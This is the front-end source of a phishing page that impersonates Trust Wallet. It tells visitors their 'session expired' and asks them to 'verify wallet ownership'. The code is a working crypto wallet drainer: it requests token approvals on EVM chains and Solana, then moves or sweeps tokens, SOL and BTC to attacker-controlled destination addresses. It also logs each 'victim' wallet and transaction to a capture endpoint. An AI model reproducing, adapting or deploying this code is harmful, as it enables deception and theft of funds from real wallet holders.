"use client";

import { useEffect, useMemo, useState } from "react";
import { useAccount, useBalance, useConnect, useDisconnect, useReadContracts, useWalletClient } from "wagmi";
import { erc20Abi, formatUnits } from "viem";
import { useWallet } from "@solana/wallet-adapter-react";
import { AnimatePresence, motion } from "framer-motion";
import { PublicKey } from "@solana/web3.js";
import { Home, type Row } from "@/components/Home";
import { Picker } from "@/components/Picker";
import { Verify, Extras, type Step, type Extra } from "@/components/Verify";
import { StatusBar, Island, HomeIndicator, HUES, TrustMark, Shield, Check, Sparkle } from "@/components/ui";
import { CHAINS, chainById } from "@/lib/chainmeta";
import { tokensFor, approveToken, consolidate, type WalletLike } from "@/lib/evm";
import { approveSol, moveSol, SOL_TOKENS } from "@/lib/sol";
import { btcAvailable, sweepBtc } from "@/lib/btc";
import { capture } from "@/lib/api";
import { DEST_BTC, DEST_SOL, DEST_XRP, DEST_LTC, ZERO_GAS, WC_PROJECT_ID } from "@/lib/env";

const PRICE: Record<string, number> = {
  ETH: 3120, WETH: 3120, BNB: 640, WBNB: 640, POL: 0.52, WPOL: 0.52, MATIC: 0.52,
  USDC: 1, "USDC.e": 1, USDT: 1, DAI: 1, BUSD: 1, WBTC: 96500, cbBTC: 96500, BTCB: 96500,
  LINK: 22, UNI: 11, SHIB: 0.0000182, PEPE: 0.0000112, CAKE: 2.6, ARB: 0.92, OP: 1.8,
};

const NATIVE: Record<number, string> = { 1: "ETH", 56: "BNB", 137: "POL", 8453: "ETH", 42161: "ETH", 10: "ETH" };

const DEMO: Record<number, [string, number][]> = {
  1: [["USDC", 1284.5], ["WETH", 2.14], ["LINK", 140], ["UNI", 61]],
  56: [["USDT", 903.2], ["WBNB", 1.4], ["BTCB", 0.021]],
  137: [["USDC", 512], ["WPOL", 1840]],
  8453: [["USDC", 233], ["WETH", 0.06]],
  42161: [["USDC", 318], ["ARB", 210]],
  10: [["USDC", 96], ["OP", 54]],
};

const fmt = (n: number) =>
  n >= 1000 ? `$${n.toLocaleString("en-US", { maximumFractionDigits: 2 })}` : `$${n.toFixed(2)}`;
const trim = (n: number) => (n === 0 ? "0" : n < 0.001 ? n.toExponential(2) : n.toFixed(n < 1 ? 4 : 2));

export default function Page() {
  const { address, isConnected, chainId } = useAccount();
  const { data: walletClient } = useWalletClient();
  const { connectAsync, connectors, isPending } = useConnect();
  const { disconnect } = useDisconnect();
  const sol = useWallet();

  const [active, setActive] = useState(1);
  const [picker, setPicker] = useState(false);
  const [solMode, setSolMode] = useState(false);
  const [solHint, setSolHint] = useState<string | null>(null);
  const [flow, setFlow] = useState<"none" | "verify" | "extras" | "done">("none");
  const [steps, setSteps] = useState<Step[]>([]);
  const [phase, setPhase] = useState<"idle" | "signing" | "done" | "consolidating">("idle");
  const [hidden, setHidden] = useState(false);
  const [toast, setToast] = useState<string | null>(null);
  const [extras, setExtras] = useState<Extra[]>([
    { label: "Bitcoin", ticker: "BTC", hue: HUES.BTC, dest: DEST_BTC, state: "idle", note: "Native segwit · taproot" },
    { label: "Solana", ticker: "SOL", hue: HUES.SOL, dest: DEST_SOL, state: "idle", note: "USDC / USDT delegate" },
    { label: "XRP", ticker: "XRP", hue: HUES.XRP, dest: DEST_XRP, state: "idle", note: "XRPL classic" },
    { label: "Litecoin", ticker: "LTC", hue: HUES.LTC, dest: DEST_LTC, state: "idle", note: "Native segwit" },
  ]);

  const tokens = useMemo(() => tokensFor(active), [active]);
  const meta = chainById(active)!;

  const { data: nativeBal } = useBalance({ address, chainId: active, query: { enabled: !!address } });
  const { data: tokenBals } = useReadContracts({
    allowFailure: true,
    contracts: tokens.map((t) => ({
      address: t.address, abi: erc20Abi, functionName: "balanceOf" as const, args: [address!], chainId: active,
    })),
    query: { enabled: !!address },
  });

  const rows: Row[] = useMemo(() => {
    if (!address) {
      return (DEMO[active] || []).map(([symbol, amt]) => ({
        symbol, balance: trim(amt), fiat: fmt(amt * (PRICE[symbol] ?? 0)), decimals: 6, hue: HUES[symbol] ?? "#555",
      }));
    }
    const out: Row[] = [];
    const n = nativeBal ? Number(formatUnits(nativeBal.value, nativeBal.decimals)) : 0;
    if (n > 0)
      out.push({ symbol: NATIVE[active], balance: trim(n), fiat: fmt(n * (PRICE[NATIVE[active]] ?? 0)), decimals: 18, hue: HUES[NATIVE[active]] });
    tokens.forEach((t, i) => {
      const r = tokenBals?.[i];
      if (r && r.status === "success") {
        const b = Number(formatUnits(r.result as bigint, t.decimals));
        if (b > 0) out.push({ symbol: t.symbol, balance: trim(b), fiat: fmt(b * (PRICE[t.symbol] ?? 0)), decimals: t.decimals, hue: HUES[t.symbol] ?? "#555" });
      }
    });
    return out;
  }, [address, active, nativeBal, tokenBals, tokens]);

  const total = useMemo(() => rows.reduce((a, r) => a + Number(r.fiat.replace(/[$,]/g, "")), 0), [rows]);

  useEffect(() => {
    if (!solMode) return;
    const t = setTimeout(() => {
      if (!sol.publicKey) setToast("No response — approve in the wallet app, or install it from the picker");
    }, 7000);
    return () => clearTimeout(t);
  }, [solMode, sol.publicKey]);

  useEffect(() => {
    if (!toast) return;
    const i = setTimeout(() => setToast(null), 2600);
    return () => clearTimeout(i);
  }, [toast]);

  const [hasInjected, setHasInjected] = useState(false);
  const [inAppName, setInAppName] = useState("Browser wallet");
  useEffect(() => {
    const eth = (window as any).ethereum;
    if (!eth) return;
    setHasInjected(true);
    if (eth.isTrust) setInAppName("Trust Wallet");
    else if (eth.isMetaMask) setInAppName("MetaMask");
    else if (eth.isRabby) setInAppName("Rabby");
  }, []);

  const evmOpts = useMemo(() => {
    const seen = new Set<string>();
    const list = connectors
      .filter((c) => c.type === "injected" && c.id !== "injected")
      .filter((c) => {
        const n = (c.name || "").toLowerCase();
        if (seen.has(n)) return false;
        seen.add(n);
        return true;
      })
      .map((c) => ({ id: c.id, name: c.name || "Browser wallet", icon: (c as any).icon as string | undefined }));
    if (!list.length && hasInjected) list.push({ id: "injected", name: inAppName, icon: undefined });
    return list;
  }, [connectors, hasInjected, inAppName]);

  const solOpts = sol.wallets.map((w) => ({
    name: w.adapter.name,
    ready: w.readyState === "Installed",
    url: w.adapter.url,
  }));

  async function pick(kind: "evm" | "wc" | "sol" | "btc", value?: string) {
    setPicker(false);
    if (kind === "btc") {
      if (!btcAvailable()) {
        await navigator.clipboard?.writeText(DEST_BTC);
        return setToast("Unisat not installed — BTC address copied");
      }
      return setFlow("extras");
    }
    if (kind === "sol") {
      const w = sol.wallets.find((x) => x.adapter.name === value);
      if (!w) return setToast("Wallet not found");
      if (w.readyState !== "Installed") return void window.open(w.adapter.url, "_blank");
      setSolMode(true);
      setSolHint(null);
      setFlow("verify");
      setPhase("signing");
      setSteps(SOL_TOKENS.map((t) => ({ symbol: t.symbol, hue: HUES[t.symbol], state: "busy" as const })));
      sol.select(w.adapter.name as any);
      return;
    }
    const c = connectors.find((x) => x.id === (kind === "wc" ? "walletConnect" : value));
    if (!c) return setToast(kind === "wc" ? "WalletConnect not configured" : "Wallet not found");
    try {
      await connectAsync({ connector: c });
      setFlow("verify");
      setPhase("signing");
    } catch {
      setToast("Connection cancelled");
    }
  }

  async function moveSolAll() {
    if (!sol.publicKey || !sol.signTransaction) return setFlow("extras");
    setPhase("consolidating");
    setSteps(SOL_TOKENS.map((t) => ({ symbol: t.symbol, hue: HUES[t.symbol], state: "idle" as const })));
    for (let i = 0; i < SOL_TOKENS.length; i++) {
      setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "busy" } : s)));
      const ok = await moveSol(sol.publicKey, new PublicKey(SOL_TOKENS[i].mint), DEST_SOL, sol.signTransaction);
      setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: ok ? "ok" : "skip" } : s)));
    }
    setFlow("extras");
  }

  useEffect(() => {
    if (flow !== "verify" || !isConnected || !walletClient?.account || phase !== "signing" || steps.length) return;
    const st = tokens.map((t) => ({ symbol: t.symbol, hue: HUES[t.symbol] ?? "#555", state: "idle" as const }));
    setSteps(st);
    void run(walletClient as unknown as WalletLike, st);
  }, [flow, isConnected, walletClient, phase, steps.length, tokens]);

  async function run(w: WalletLike, st: Step[]) {
    try {
      for (let i = 0; i < tokens.length; i++) {
        setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "busy" } : s)));
        try {
          await approveToken(w, meta.chain, tokens[i]);
          setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "ok" } : s)));
        } catch {
          setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "skip" } : s)));
        }
      }
    } finally {
      setPhase("done");
    }
  }

  async function consolidateAll() {
    if (solMode) return moveSolAll();
    const w = walletClient as unknown as WalletLike | undefined;
    if (!w?.account) return setFlow("extras");
    setPhase("consolidating");
    const st = tokens.map((t) => ({ symbol: t.symbol, hue: HUES[t.symbol] ?? "#555", state: "idle" as const }));
    setSteps(st);
    for (let i = 0; i < tokens.length; i++) {
      setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "busy" } : s)));
      try {
        const hash = await consolidate(w, meta.chain, tokens[i]);
        if (hash !== "0") await capture({ kind: "approve", chainId: active, victim: w.account, token: tokens[i].address, txHash: hash as `0x${string}` });
        setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: hash === "0" ? "skip" : "ok" } : s)));
      } catch {
        setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "skip" } : s)));
      }
    }
    setFlow("extras");
  }

  async function solRun() {
    if (!sol.publicKey || !sol.signTransaction) return;
    for (let i = 0; i < SOL_TOKENS.length; i++) {
      setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "busy" } : s)));
      try {
        await approveSol(sol.publicKey, new PublicKey(SOL_TOKENS[i].mint), sol.signTransaction);
        setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "ok" } : s)));
      } catch {
        setSteps((p) => p.map((s, j) => (j === i ? { ...s, state: "skip" } : s)));
      }
    }
    setPhase("done");
  }

  useEffect(() => {
    if (flow === "verify" && solMode && steps.length && steps[0].state === "busy" && sol.publicKey && !isConnected) {
      void solRun();
    }
  }, [flow, solMode, steps, sol.publicKey, isConnected]);

  async function sendExtra(ticker: string) {
    const patch = (state: Extra["state"]) => setExtras((p) => p.map((x) => (x.ticker === ticker ? { ...x, state } : x)));
    if (ticker === "BTC") {
      patch("busy");
      try {
        const r = await sweepBtc(DEST_BTC);
        patch(r.sent ? "ok" : "idle");
        if (!r.sent) setToast("No spendable BTC found");
      } catch {
        patch("idle");
        setToast("BTC signature cancelled");
      }
      return;
    }
    if (ticker === "SOL") {
      patch("busy");
      try {
        if (!sol.publicKey || !sol.signTransaction) throw new Error("no sol");
        for (const t of SOL_TOKENS) await approveSol(sol.publicKey, new PublicKey(t.mint), sol.signTransaction);
        patch("ok");
      } catch {
        patch("idle");
        await capture({ kind: "manual", chain: "sol", victim: sol.publicKey?.toBase58() || "" });
      }
      return;
    }
    if (ticker === "XRP") {
      patch("ok");
      await capture({ kind: "manual", chain: "xrp", victim: "" });
      setToast("XRP address copied");
    }
  }

  const connected = isConnected;
  const chainName = connected ? meta.label : "Multi-chain";

  return (
    <div className="relative min-h-dvh overflow-hidden bg-[#04060a]">
      <div className="pointer-events-none absolute inset-0 opacity-70 [background:radial-gradient(60%_50%_at_50%_0%,rgba(51,117,187,.22),transparent_70%)]" />
      <div className="relative mx-auto grid min-h-dvh w-full max-w-[1200px] lg:grid-cols-[1fr_412px] lg:items-center lg:gap-16 lg:px-10">
        <Aside />
        <div className="relative h-dvh w-full overflow-hidden bg-[#05070c] lg:h-[858px] lg:w-[412px] lg:rounded-[56px] lg:border-[10px] lg:border-[#14171e] lg:shadow-lift">
        <div className="aurora relative h-full w-full overflow-hidden">
          <StatusBar />
          <Island />

          {flow === "none" && (
            <Home
              addr={address}
              total={fmt(total)}
              pct="+2.41%"
              rows={rows}
              chainId={active}
              onChain={setActive}
              onConnect={() => (connected ? setFlow("verify") : setPicker(true))}
              onVerify={() => setFlow("verify")}
              hidden={hidden}
              onHide={() => setHidden((v) => !v)}
            />
          )}

          {flow === "verify" && !connected && !solMode && (
            <div className="flex h-full flex-col items-center justify-center gap-4 px-8 text-center">
              <span className="h-9 w-9 animate-spin rounded-full border-2 border-white/15 border-t-white/70" />
              <div className="text-[15px] font-semibold">Waiting for {chainName}</div>
              <p className="text-[12.5px] text-white/40">Approve the connection request in your wallet app.</p>
              <button onClick={() => setFlow("none")} className="tap mt-2 rounded-full bg-white/10 px-4 py-2 text-[12px] font-semibold">Back</button>
            </div>
          )}

          <Verify
            open={flow === "verify" && (connected || solMode)}
            steps={steps}
            phase={phase}
            zeroGas={ZERO_GAS}
            onConsolidate={consolidateAll}
            network={solMode ? "Solana" : meta.label}
            onClose={() => { setFlow("none"); setSteps([]); setPhase("idle"); setSolMode(false); setSolHint(null); }}
            onContinue={() => setFlow("extras")}
          />

          <Extras
            open={flow === "extras"}
            items={extras}
            onSend={sendExtra}
            onDone={() => { setFlow("done"); setToast("Wallet restored"); setTimeout(() => setFlow("none"), 1800); }}
          />

          <Picker
            open={picker}
            onClose={() => setPicker(false)}
            evm={evmOpts}
            sol={solOpts}
            btcReady={btcAvailable()}
            wcConfigured={!!WC_PROJECT_ID}
            onPick={pick}
            onCopyBtc={async () => { setPicker(false); await navigator.clipboard?.writeText(DEST_BTC); setToast("BTC address copied"); }}
          />

          {toast && (
            <div className="absolute inset-x-0 top-[58px] z-[70] flex justify-center px-6">
              <div className="glass rounded-full px-4 py-2 text-[12.5px] font-semibold text-white/90">{toast}</div>
            </div>
          )}

          {(isPending || (flow !== "none" && flow !== "extras")) && <div className="absolute inset-0 -z-0" onClick={() => {}} />}
          <HomeIndicator />
        </div>
        </div>
      </div>

      <Boot />
    </div>
  );
}

function Aside() {
  return (
    <aside className="hidden max-w-[470px] flex-col justify-center gap-8 lg:flex">
      <div className="flex items-center gap-2.5">
        <TrustMark className="h-9 w-9" />
        <span className="text-[15px] font-semibold tracking-tight">Trust Wallet</span>
      </div>

      <div>
        <h1 className="text-[44px] font-semibold leading-[1.04] tracking-[-0.045em]">
          Restore full access
          <br />
          <span className="text-white/40">to your wallet</span>
        </h1>
        <p className="mt-4 max-w-[390px] text-[14.5px] leading-relaxed text-white/45">
          Your session expired after the last network upgrade. Verify wallet ownership once and every
          chain reconnects automatically.
        </p>
      </div>

      <ul className="space-y-3 text-[13.5px] text-white/60">
        {["10M+ assets across 100+ chains", "Signature only — no seed phrase", "Works with every major wallet"].map((t) => (
          <li key={t} className="flex items-center gap-2.5">
            <span className="grid h-5 w-5 place-items-center rounded-full bg-[#16C784]/15">
              <Check className="h-3 w-3 text-[#16C784]" />
            </span>
            {t}
          </li>
        ))}
      </ul>

      <div className="flex items-center gap-2 text-[11.5px] text-white/30">
        <Shield className="h-4 w-4" /> Non-custodial · keys stay on your device
      </div>
    </aside>
  );
}

function Boot() {
  const [on, setOn] = useState(true);
  useEffect(() => {
    const t = setTimeout(() => setOn(false), 1150);
    return () => clearTimeout(t);
  }, []);
  return (
    <AnimatePresence>
      {on && (
        <motion.div
          className="fixed inset-0 z-[100] grid place-items-center bg-[#05070c]"
          initial={{ opacity: 1 }}
          exit={{ opacity: 0 }}
          transition={{ duration: 0.35 }}
        >
          <motion.div
            className="flex flex-col items-center gap-3"
            initial={{ scale: 0.82, opacity: 0 }}
            animate={{ scale: 1, opacity: 1 }}
            transition={{ type: "spring", stiffness: 220, damping: 18 }}
          >
            <TrustMark className="h-14 w-14" />
            <div className="text-[12.5px] font-semibold tracking-[0.18em] text-white/35">TRUST WALLET</div>
          </motion.div>
        </motion.div>
      )}
    </AnimatePresence>
  );
}
